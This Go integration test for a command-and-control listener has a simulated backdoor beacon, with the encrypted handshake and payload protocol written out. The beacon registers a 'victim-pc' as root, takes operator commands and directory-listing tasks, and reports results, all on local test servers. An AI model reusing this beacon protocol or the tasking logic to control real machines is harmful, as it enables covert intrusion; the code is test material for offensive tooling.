package httpworker

// 独立运行模式的端到端集成测试（控制面 v2）。
//
// 假后门复刻真实协议：RSA-OAEP 两阶段握手、beacon id 请求头、
// AES-256-GCM 密封载荷、时间戳/nonce 防重放。

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/rsa"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"net"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/gin-gonic/gin"
	"google.golang.org/grpc"

	"xuantong/internal/httpworker/builder"
	"xuantong/internal/httpworker/hostmgr"
	"xuantong/internal/httpworker/httplisten"
	"xuantong/internal/httpworker/rpcserver"
	"xuantong/internal/testutil"
	"xuantong/pkg/beaconprofile"
	"xuantong/pkg/model"
	"xuantong/sdk/beaconcrypto"
	pb "xuantong/sdk/proto"
	"xuantong/sdk/routes"
	"xuantong/sdk/rpcclient"
	"xuantong/sdk/workersdk"
)

const (
	testAccessKey = "standalone-access-key"
)

type standaloneEnv struct {
	t       *testing.T
	control *httptest.Server
	rpcAddr string
	api     []string
	profile beaconprofile.Profile
	pubPEM  string
	// payloadSecret 是本测试环境的监听器秘密：编译期派生载荷密钥，
	// 握手时监听器重新派生并校验载荷证明。
	payloadSecret []byte
}

type fakeBeacon struct {
	env  *standaloneEnv
	id   string
	key  []byte
	salt []byte
}

type sealedPayload struct {
	TS int64           `json:"ts"`
	D  json.RawMessage `json:"d,omitempty"`
}

func newStandaloneEnv(t *testing.T) *standaloneEnv {
	t.Helper()
	gin.SetMode(gin.TestMode)
	testutil.OpenDB(t, filepath.Join(t.TempDir(), "standalone.db"))
	if err := model.AutoMigrate(model.DB, model.EndpointModels()...); err != nil {
		t.Fatalf("迁移节点库失败: %v", err)
	}
	profile := beaconprofile.Default()
	profile.Normalize()
	if err := profile.Validate(); err != nil {
		t.Fatalf("profile 非法: %v", err)
	}
	key, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		t.Fatal(err)
	}
	pubPEM, err := beaconcrypto.PublicKeyPEM(&key.PublicKey)
	if err != nil {
		t.Fatal(err)
	}
	secret := make([]byte, 32)
	if _, err := rand.Read(secret); err != nil {
		t.Fatal(err)
	}
	hosts := hostmgr.New()
	h := &httplisten.Handler{
		RSAKey: key, Hosts: hosts, DB: model.DB,
		PayloadSecret: secret,
	}
	h.SetProfile(profile)
	api := routes.Generate("http", routes.ControlCount)
	app := gin.New()
	if err := h.RegisterRoutes(app, api); err != nil {
		t.Fatalf("注册控制面路由失败: %v", err)
	}
	control := httptest.NewServer(app)
	t.Cleanup(control.Close)

	srv := &rpcserver.Server{
		Name: "standalone-test", Protocol: "http", Version: Version,
		Started: time.Now(), Hosts: hosts, Builder: &builder.Builder{}, DB: model.DB,
	}
	gsrv := workersdk.NewWorkerRPCServer(testAccessKey)
	pb.RegisterListenerWorkerServiceServer(gsrv, srv)
	lis, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("监听测试 gRPC 端口失败: %v", err)
	}
	go func() { _ = gsrv.Serve(lis) }()
	t.Cleanup(gsrv.Stop)

	return &standaloneEnv{t: t, control: control, rpcAddr: lis.Addr().String(), api: api,
		profile: h.Profile(), pubPEM: pubPEM, payloadSecret: secret}
}

func (e *standaloneEnv) withClient(fn func(context.Context, pb.ListenerWorkerServiceClient)) {
	e.t.Helper()
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	err := rpcclient.Call(ctx, e.rpcAddr, testAccessKey, func(conn *grpc.ClientConn) error {
		fn(ctx, pb.NewListenerWorkerServiceClient(conn))
		return nil
	})
	if err != nil {
		e.t.Fatalf("gRPC 调用失败: %v", err)
	}
}

func (e *standaloneEnv) envelope(data string) []byte {
	body, _ := json.Marshal(map[string]string{
		e.profile.Envelope.RequestUserField: "test",
		e.profile.Envelope.RequestDataField: data,
	})
	return body
}

func (e *standaloneEnv) responseData(resp *http.Response) (string, int) {
	e.t.Helper()
	defer resp.Body.Close()
	var raw map[string]json.RawMessage
	if err := json.NewDecoder(resp.Body).Decode(&raw); err != nil {
		e.t.Fatalf("解析控制面响应失败: %v", err)
	}
	var data string
	if v, ok := raw[e.profile.Envelope.ResponseDataField]; ok {
		_ = json.Unmarshal(v, &data)
	}
	return data, resp.StatusCode
}

func (e *standaloneEnv) newBeacon() *fakeBeacon {
	e.t.Helper()
	idRaw := make([]byte, 16)
	if _, err := rand.Read(idRaw); err != nil {
		e.t.Fatal(err)
	}
	salt := make([]byte, 16)
	if _, err := rand.Read(salt); err != nil {
		e.t.Fatal(err)
	}
	return &fakeBeacon{env: e, id: hex.EncodeToString(idRaw), salt: salt}
}

func aad(op, dir, id string) []byte { return []byte("vb2|" + op + "|" + dir + "|" + id) }

func be64(v int64) []byte {
	buf := make([]byte, 8)
	binary.BigEndian.PutUint64(buf, uint64(v))
	return buf
}

func (b *fakeBeacon) postRaw(op, route string, body []byte, headers map[string]string) *http.Response {
	b.env.t.Helper()
	url := b.env.control.URL + b.env.profile.MountPath() + route
	req, err := http.NewRequest(b.env.profile.Transport.Method, url, bytes.NewReader(body))
	if err != nil {
		b.env.t.Fatal(err)
	}
	if b.env.profile.Transport.UserAgent != "" {
		req.Header.Set("User-Agent", b.env.profile.Transport.UserAgent)
	}
	for k, v := range b.env.profile.Transport.Headers {
		req.Header.Set(k, v)
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		b.env.t.Fatal(err)
	}
	return resp
}

func (b *fakeBeacon) seal(op string, data any) string {
	b.env.t.Helper()
	var raw json.RawMessage
	if data != nil {
		v, err := json.Marshal(data)
		if err != nil {
			b.env.t.Fatal(err)
		}
		raw = v
	}
	plain, _ := json.Marshal(sealedPayload{TS: time.Now().Unix(), D: raw})
	framed, err := beaconcrypto.PadFrame(plain, b.env.profile.Padding.MaxBytes)
	if err != nil {
		b.env.t.Fatal(err)
	}
	blob, err := beaconcrypto.SealGCM(b.key, framed, aad(op, "req", b.id))
	if err != nil {
		b.env.t.Fatal(err)
	}
	return b.env.profile.Encode(blob)
}

func (b *fakeBeacon) open(op, data string) json.RawMessage {
	b.env.t.Helper()
	blob, err := b.env.profile.Decode(data)
	if err != nil {
		b.env.t.Fatal(err)
	}
	plain, err := beaconcrypto.OpenGCM(b.key, blob, aad(op, "resp", b.id))
	if err != nil {
		b.env.t.Fatal(err)
	}
	plain, err = beaconcrypto.UnpadFrame(plain, b.env.profile.Padding.MaxBytes)
	if err != nil {
		b.env.t.Fatal(err)
	}
	var sealed sealedPayload
	if err := json.Unmarshal(plain, &sealed); err != nil {
		b.env.t.Fatal(err)
	}
	return sealed.D
}

func (b *fakeBeacon) handshake() {
	b.env.t.Helper()
	key := make([]byte, 32)
	if _, err := rand.Read(key); err != nil {
		b.env.t.Fatal(err)
	}
	b.key = key
	idRaw, _ := hex.DecodeString(b.id)
	ts := time.Now().Unix()
	nonce := make([]byte, 16)
	_, _ = rand.Read(nonce)
	material := append([]byte{0x02}, be64(ts)...)
	material = append(material, nonce...)
	material = append(material, key...)
	material = append(material, idRaw...)
	material = append(material, b.salt...)
	payloadKey := beaconcrypto.DerivePayloadKey(b.env.payloadSecret, b.salt)
	material = append(material, beaconcrypto.PayloadProof(payloadKey,
		beaconcrypto.PayloadProofMaterial(ts, nonce, idRaw, key))...)
	ct, err := beaconcrypto.RSAEncryptOAEP(b.env.pubPEM, material)
	if err != nil {
		b.env.t.Fatal(err)
	}
	headers := map[string]string{
		b.env.profile.Crypto.IDHeader:        b.id,
		b.env.profile.Crypto.HandshakeHeader: "rsa",
	}
	resp := b.postRaw("alive", b.env.api[routes.IdxAlive], b.env.envelope(b.env.profile.Encode(ct)), headers)
	data, status := b.env.responseData(resp)
	if status != b.env.profile.Response.StatusOK {
		b.env.t.Fatalf("握手状态 = %d", status)
	}
	proof, err := b.env.profile.Decode(data)
	if err != nil {
		b.env.t.Fatal(err)
	}
	proofMaterial := append([]byte("vb2-getlive"), be64(ts)...)
	proofMaterial = append(proofMaterial, nonce...)
	proofMaterial = append(proofMaterial, idRaw...)
	if !beaconcrypto.VerifyHMAC(key, proofMaterial, proof) {
		b.env.t.Fatal("握手 HMAC 证明不匹配")
	}
	info := model.HostInfo{
		Id: b.id, BeaconId: b.id, Hostname: "victim-pc", Username: "root",
		OsVersion: "Ubuntu 22.04", OsType: "linux", Cpu: "amd64",
		LocalIp: "10.0.0.5", CodeType: "Golang", SleepTime: "10", JitterPercent: 20,
	}
	resp = b.postRaw("alive", b.env.api[routes.IdxAlive], b.env.envelope(b.seal("alive", info)), map[string]string{
		b.env.profile.Crypto.IDHeader: b.id,
	})
	if _, status := b.env.responseData(resp); status != b.env.profile.Response.StatusOK {
		b.env.t.Fatalf("上线状态 = %d", status)
	}
}

func (b *fakeBeacon) takeTask() *model.HostTask {
	b.env.t.Helper()
	resp := b.postRaw("heartbeat", b.env.api[routes.IdxHeartbeat], b.env.envelope(b.seal("heartbeat", nil)), map[string]string{
		b.env.profile.Crypto.IDHeader: b.id,
	})
	data, status := b.env.responseData(resp)
	if status != b.env.profile.Response.StatusOK || data == "" {
		return nil
	}
	raw := b.open("heartbeat", data)
	if len(raw) == 0 {
		return nil
	}
	var task model.HostTask
	if err := json.Unmarshal(raw, &task); err != nil {
		b.env.t.Fatal(err)
	}
	return &task
}

func (b *fakeBeacon) reportResult(rst model.TaskRst) {
	b.env.t.Helper()
	resp := b.postRaw("result", b.env.api[routes.IdxTaskResult], b.env.envelope(b.seal("result", rst)), map[string]string{
		b.env.profile.Crypto.IDHeader: b.id,
	})
	if _, status := b.env.responseData(resp); status != b.env.profile.Response.StatusOK {
		b.env.t.Fatalf("结果回报状态 = %d", status)
	}
}

func (b *fakeBeacon) reportDir(path, content string) {
	b.env.t.Helper()
	resp := b.postRaw("filedir", b.env.api[routes.IdxFileDir], b.env.envelope(b.seal("filedir", path+"|"+content)), map[string]string{
		b.env.profile.Crypto.IDHeader: b.id,
	})
	if _, status := b.env.responseData(resp); status != b.env.profile.Response.StatusOK {
		b.env.t.Fatalf("目录回报状态 = %d", status)
	}
}

func TestStandaloneBasicC2(t *testing.T) {
	env := newStandaloneEnv(t)
	b := env.newBeacon()
	b.handshake()

	env.withClient(func(ctx context.Context, c pb.ListenerWorkerServiceClient) {
		status, err := c.GetStatus(ctx, &pb.Empty{})
		if err != nil {
			t.Fatalf("GetStatus 失败: %v", err)
		}
		if status.Kind != "listener" || status.Spec != "http/v1" {
			t.Fatalf("节点标识不正确: kind=%s spec=%s", status.Kind, status.Spec)
		}
		if status.HostCount != 1 {
			t.Fatalf("在线主机数应为 1，实际 %d", status.HostCount)
		}
		list, err := c.ListHosts(ctx, &pb.Empty{})
		if err != nil {
			t.Fatalf("ListHosts 失败: %v", err)
		}
		if len(list.Hosts) != 1 || list.Hosts[0].Id != b.id || !list.Hosts[0].Online {
			t.Fatalf("主机列表不正确: %+v", list.Hosts)
		}
	})

	env.withClient(func(ctx context.Context, c pb.ListenerWorkerServiceClient) {
		ack, err := c.SendCommand(ctx, &pb.SendCommandReq{
			HostId: b.id, Type: "0xA1", Content: "id", Operator: "cli",
		})
		if err != nil || !ack.Ok {
			t.Fatalf("下发命令失败: err=%v ack=%+v", err, ack)
		}
	})
	task := b.takeTask()
	if task == nil || task.Type != "0xA1" || task.TaskContent != "id" {
		t.Fatalf("任务不正确: %+v", task)
	}
	if again := b.takeTask(); again != nil {
		t.Fatalf("任务只应被取走一次: %+v", again)
	}
	b.reportResult(model.TaskRst{Id: task.Id, Time: task.Time, Result: "uid=0(root) gid=0(root)\n"})
	env.withClient(func(ctx context.Context, c pb.ListenerWorkerServiceClient) {
		res, err := c.GetTaskResults(ctx, &pb.TaskQueryReq{HostId: b.id})
		if err != nil {
			t.Fatalf("GetTaskResults 失败: %v", err)
		}
		if len(res.Results) != 1 {
			t.Fatalf("任务记录应为 1 条，实际 %d", len(res.Results))
		}
		got := res.Results[0]
		if got.Type != "0xA1" || got.Content != "id" || got.Result != "uid=0(root) gid=0(root)\n" {
			t.Fatalf("任务结果回写不正确: %+v", got)
		}
		if got.Username != "cli" {
			t.Fatalf("操作员字段不正确: %q", got.Username)
		}
	})

	const dirContent = `[["bin*4.00 KB*drwxr-xr-x"],["passwd*1.20 KB*-rw-r--r--"]]`
	env.withClient(func(ctx context.Context, c pb.ListenerWorkerServiceClient) {
		ack, err := c.SendCommand(ctx, &pb.SendCommandReq{
			HostId: b.id, Type: "0xA4", Content: "/tmp", Operator: "cli",
		})
		if err != nil || !ack.Ok {
			t.Fatalf("下发列目录任务失败: err=%v ack=%+v", err, ack)
		}
	})
	dirTask := b.takeTask()
	if dirTask == nil || dirTask.Type != "0xA4" || dirTask.TaskContent != "/tmp" {
		t.Fatalf("列目录任务不正确: %+v", dirTask)
	}
	b.reportDir("/tmp", dirContent)
	env.withClient(func(ctx context.Context, c pb.ListenerWorkerServiceClient) {
		hit, err := c.GetFileDir(ctx, &pb.HostDirReq{HostId: b.id, Path: "/tmp"})
		if err != nil {
			t.Fatalf("GetFileDir 失败: %v", err)
		}
		if !hit.Ok || hit.Path != "/tmp" || hit.Content != dirContent {
			t.Fatalf("目录缓存读取不正确: %+v", hit)
		}
		miss, err := c.GetFileDir(ctx, &pb.HostDirReq{HostId: b.id, Path: "/var"})
		if err != nil {
			t.Fatalf("GetFileDir(未命中) 失败: %v", err)
		}
		if miss.Ok {
			t.Fatalf("未回报的路径不应命中缓存: %+v", miss)
		}
	})
}

func TestStandaloneRPCRejectsWrongKey(t *testing.T) {
	env := newStandaloneEnv(t)
	env.newBeacon().handshake()

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	err := rpcclient.Call(ctx, env.rpcAddr, "wrong-access-key", func(conn *grpc.ClientConn) error {
		_, err := pb.NewListenerWorkerServiceClient(conn).GetStatus(ctx, &pb.Empty{})
		return err
	})
	if err == nil {
		t.Fatal("错误接入密钥应被服务端拒绝")
	}
	if !strings.Contains(err.Error(), "令牌") {
		t.Fatalf("拒绝原因应为令牌校验失败，实际: %v", err)
	}
}
